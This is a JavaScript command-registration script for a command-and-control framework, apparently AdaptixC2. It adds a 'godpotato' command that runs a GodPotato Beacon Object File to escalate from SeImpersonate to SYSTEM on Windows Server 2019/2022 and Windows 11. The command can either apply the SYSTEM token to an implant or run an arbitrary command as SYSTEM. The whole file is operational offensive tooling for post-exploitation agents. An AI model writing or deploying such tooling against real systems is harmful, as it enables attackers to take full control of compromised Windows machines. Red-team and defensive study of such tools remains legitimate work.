var metadata = {
    name: "GodPotato-BOF",
    description: "GodPotato privilege escalation: SeImpersonate → SYSTEM (Server 2019/2022/Win11)"
};

var cmd_godpotato = ax.create_command("godpotato", "GodPotato LPE - elevate to SYSTEM via SeImpersonate. Modern replacement for JuicyPotato.", "godpotato --token\ngodpotato --run \"cmd /c whoami /all\"");
cmd_godpotato.addArgBool("--token", "Impersonate SYSTEM token on the current agent");
cmd_godpotato.addArgFlagString("--run", "command", false, "Command to run as SYSTEM in a new process");
cmd_godpotato.addArgFlagString("--pipe", "pipename", false, "Custom named pipe (default: random)");
cmd_godpotato.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let use_token = parsed_json["--token"];
    let run_command = parsed_json["command"] || "";
    let pipe = parsed_json["pipename"] || "";

    if (use_token && run_command.length) {
        throw new Error("Use only --token or --run, not both");
    }
    if (!use_token && run_command.length == 0) {
        throw new Error("Specify --token or --run <command>");
    }

    let cmd_str = use_token ? "token" : run_command;
    let bof_params = ax.bof_pack("cstr,cstr", [cmd_str, pipe]);
    let bof_path = ax.script_dir() + "godpotato." + ax.arch(id) + ".o";

    if (use_token) {
        let hook = function (task) {
            if (/Impersonated.*SYSTEM|BeaconUseToken.*success|Applied SYSTEM token/i.test(task.text)) {
                ax.agent_set_impersonate(task.agent, "SYSTEM", true);
            }
            return task;
        };
        ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "GodPotato: impersonate SYSTEM", hook);
    } else {
        ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "GodPotato: run as SYSTEM → " + run_command);
    }
});

var group_godpotato = ax.create_commands_group("GodPotato-BOF", [cmd_godpotato]);
ax.register_commands_group(group_godpotato, ["beacon", "gopher", "kharon"], ["windows"], []);
